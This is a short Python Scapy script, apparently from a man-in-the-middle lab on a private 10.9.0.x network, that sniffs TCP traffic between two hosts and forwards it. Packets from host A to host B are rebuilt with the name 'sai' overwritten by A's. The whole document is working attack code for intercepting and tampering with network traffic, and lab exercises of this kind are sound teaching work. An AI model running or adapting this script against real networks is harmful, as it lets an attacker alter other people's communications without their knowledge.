#!/usr/bin/env python3
from scapy.all import *

IP_A = "10.9.0.5"
MAC_A = "02:42:0a:09:00:05"
IP_B = "10.9.0.6"
MAC_B = "02:42:0a:09:00:06"
first_name = "sai"

def spoof_pkt(pkt):
    if pkt[IP].src == IP_A and pkt[IP].dst == IP_B:
        new_pkt = IP(bytes(pkt[IP]))
        del new_pkt.chksum
        del new_pkt[TCP].payload
        del new_pkt[TCP].chksum
        if pkt[TCP].payload:
            data = pkt[TCP].payload.load.decode()  # Decode payload to string
            new_data = data.replace(first_name, 'A' * len(first_name)).encode()  # Replace first name with A's
            send(new_pkt/new_data)
        else:
            send(new_pkt)
    elif pkt[IP].src == IP_B and pkt[IP].dst == IP_A:
        new_pkt = IP(bytes(pkt[IP]))
        del new_pkt.chksum
        del new_pkt[TCP].chksum
        send(new_pkt)

pkt = sniff(iface='eth0', filter='tcp', prn=spoof_pkt)
